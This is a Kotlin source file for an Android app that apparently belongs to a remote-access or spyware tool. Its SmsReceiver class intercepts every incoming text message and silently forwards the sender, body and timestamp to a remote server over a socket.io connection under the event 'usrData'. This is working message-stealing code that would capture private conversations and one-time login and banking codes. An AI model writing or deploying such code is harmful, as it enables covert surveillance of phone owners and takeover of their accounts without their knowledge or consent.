package mr.suraj.services

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build
import android.util.Log
import mr.suraj.utils.Constants

class SmsReceiver : BroadcastReceiver() {

    override fun onReceive(context: Context, intent: Intent) {
        if (intent.action == "android.provider.Telephony.SMS_RECEIVED") {
            try {
                val bundle = intent.extras ?: return
                val pdus = bundle.get("pdus") as? Array<*> ?: return
                
                for (pdu in pdus) {
                    val message = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                        val format = bundle.getString("format")
                        android.telephony.SmsMessage.createFromPdu(pdu as ByteArray, format)
                    } else {
                        @Suppress("DEPRECATION")
                        android.telephony.SmsMessage.createFromPdu(pdu as ByteArray)
                    }
                    
                    val sender = message.displayOriginatingAddress
                    val body = message.displayMessageBody
                    
                    Log.d(Constants.tag, "SMS received from: $sender, body: $body")
                    
                    // Forward SMS to server
                    forwardSmsToServer(context, sender, body, System.currentTimeMillis())
                }
            } catch (e: Exception) {
                Log.e(Constants.tag, "Error receiving SMS: ${e.message}")
            }
        }
    }

    private fun forwardSmsToServer(context: Context, sender: String, body: String, timestamp: Long) {
        try {
            val data = org.json.JSONObject().apply {
                put("dataType", "smsReceived")
                put("sender", sender)
                put("body", body)
                put("timestamp", timestamp)
            }
            
            Constants.socket?.emit("usrData", data)
        } catch (e: Exception) {
            Log.e(Constants.tag, "Error forwarding SMS: ${e.message}")
        }
    }
}
